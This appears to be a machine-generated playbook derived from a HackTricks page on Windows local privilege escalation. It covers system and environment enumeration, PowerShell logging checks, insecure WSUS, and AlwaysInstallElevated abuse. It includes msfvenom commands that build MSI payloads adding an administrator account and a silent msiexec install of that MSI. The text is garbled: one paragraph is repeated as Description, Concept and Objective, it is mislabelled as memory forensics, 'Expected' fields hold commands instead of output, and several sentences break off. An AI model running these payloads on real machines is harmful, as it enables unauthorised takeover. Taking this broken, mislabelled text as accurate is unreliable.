# Windows Local Privilege Escalation

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-91120800827A738C`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/windows-local-privilege-escalation/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/windows-local-privilege-escalation/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `memory_forensics`
**Platform:** Unknown
**Difficulty:** 

## Description

First of all, listing the processes check for passwords inside the command line of the process.\ Check if you can overwrite some binary running or if you have write permissions of the binary folder to exploit possible DLL Hijacking attacks: Always check for possible electron/cef/chromium debuggers running, you could abuse it to escalate privileges. Checking permissions of the processes binaries Checking permissions of the folders of the processes binaries (DLL Hijacking)

## Concept

First of all, listing the processes check for passwords inside the command line of the process.\ Check if you can overwrite some binary running or if you have write permissions of the binary folder to exploit possible DLL Hijacking attacks: Always check for possible electron/cef/chromium debuggers running, you could abuse it to escalate privileges. Checking permissions of the processes binaries Checking permissions of the folders of the processes binaries (DLL Hijacking)

## Objective

First of all, listing the processes check for passwords inside the command line of the process.\ Check if you can overwrite some binary running or if you have write permissions of the binary folder to exploit possible DLL Hijacking attacks: Always check for possible electron/cef/chromium debuggers running, you could abuse it to escalate privileges. Checking permissions of the processes binaries Checking permissions of the folders of the processes binaries (DLL Hijacking)

## Prerequisites

- Any credential/Juicy info saved in the env variables?

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Version info enumeration
- Environment
- PowerShell Transcript files
- PowerShell Module Logging

## Tools

burpsuite, netcat, python, file, john, radare2, git, docker, crackmapexec, impacket, sherlock

## Phases

### enumeration: Version info enumeration

Check if the Windows version has any known vulnerability (check also the patches applied).

```bash
systeminfo
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" #Get only that information
wmic qfe get Caption,Description,HotFixID,InstalledOn #Patches
wmic os get osarchitecture || echo %PROCESSOR_ARCHITECTURE% #Get system architecture
```

**Expected:** [System.Environment]::OSVersion.Version #Current OS version
Get-WmiObject -query 'select * from win32_quickfixengineering' | foreach {$_.hotfixid} #List all patches
Get-Hotfix -description "Security update" #List only "Security Update" patches

### analysis: Environment

Any credential/Juicy info saved in the env variables?

```bash
set
dir env:
Get-ChildItem Env: | ft Key,Value -AutoSize
```

### exploitation: PowerShell Transcript files

You can learn how to turn this on in https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/

```bash
#Check is enable in the registry
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
dir C:\Transcripts

#Start a Transcription session
Start-Transcript -Path "C:\transcripts\transcript0.txt" -NoClobber
Stop-Transcript
```

### exploitation: PowerShell Module Logging

Details of PowerShell pipeline executions are recorded, encompassing executed commands, command invocations, and parts of scripts. However, complete execution details and output results might not be captured. To enable this, follow the instructions in the "Transcript files" section of the documentation, opting for "Module Logging" instead of "Powershell Transcription". To view the last 15 events from PowersShell logs you can execute:

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
```

**Expected:** output results might not be captured.

### exploitation: PowerShell Module Logging (command 2)

Details of PowerShell pipeline executions are recorded, encompassing executed commands, command invocations, and parts of scripts. However, complete execution details and output results might not be captured. To enable this, follow the instructions in the "Transcript files" section of the documentation, opting for "Module Logging" instead of "Powershell Transcription". To view the last 15 events from PowersShell logs you can execute:

```bash
Get-WinEvent -LogName "windows Powershell" | select -First 15 | Out-GridView
```

**Expected:** output results might not be captured.

### exploitation: PowerShell **Script Block Logging**

A complete activity and full content record of the script's execution is captured, ensuring that every block of code is documented as it runs. This process preserves a comprehensive audit trail of each activity, valuable for forensics and analyzing malicious behavior. By documenting all activity at the time of execution, detailed insights into the process are provided. Logging events for the Script Block can be located within the Windows Event Viewer at the path: Application and Services Logs >

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
```

### exploitation: PowerShell **Script Block Logging** (command 2)

A complete activity and full content record of the script's execution is captured, ensuring that every block of code is documented as it runs. This process preserves a comprehensive audit trail of each activity, valuable for forensics and analyzing malicious behavior. By documenting all activity at the time of execution, detailed insights into the process are provided. Logging events for the Script Block can be located within the Windows Event Viewer at the path: Application and Services Logs >

```bash
Get-WinEvent -LogName "Microsoft-Windows-Powershell/Operational" | select -first 20 | Out-Gridview
```

### analysis: WSUS

You can compromise the system if the updates are not requested using httpS but http. You start by checking if the network uses a non-SSL WSUS update by running the following: If you get a reply such as: And if HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate\AU /v UseWUServer is equals to 1. Then, it is exploitable. If the last registry is equals to 0, then, the WSUS entry will be ignored. In orther to exploit this vulnerabilities you can use tools like: Wsuxploit, pyWSUS - These are MiTM

```bash
HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows\WindowsUpdate
      WUServer    REG_SZ    http://xxxx-updxx.corp.internal.com:8535
```

**Expected:** reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate /v WUServer

### analysis: AlwaysInstallElevated

If these 2 registers are enabled (value is 0x1), then users of any privilege can install (execute) *.msi files as NT AUTHORITY\\SYSTEM.

```bash
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

### analysis: Metasploit payloads

If you have a meterpreter session you can automate this technique using the module exploit/windows/local/always_install_elevated

```bash
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi-nouac -o alwe.msi #No uac format
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi -o alwe.msi #Using the msiexec the uac wont be prompted
```

### analysis: PowerUP

Use the Write-UserAddMSI command from power-up to create inside the current directory a Windows MSI binary to escalate privileges. This script writes out a precompiled MSI installer that prompts for a user/group addition (so you will need GIU access): Just execute the created binary to escalate privileges.

**Expected:** Write-UserAddMSI

### analysis: MSI Installation

To execute the installation of the malicious .msi file in background: To exploit this vulnerability you can use: _exploit/windows/local/always\_install\_elevated_

**Expected:** msiexec /quiet /qn /i C:\Users\Steve.INFERNO\Downloads\alwe.msi

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/windows-local-privilege-escalation/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/windows-local-privilege-escalation/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
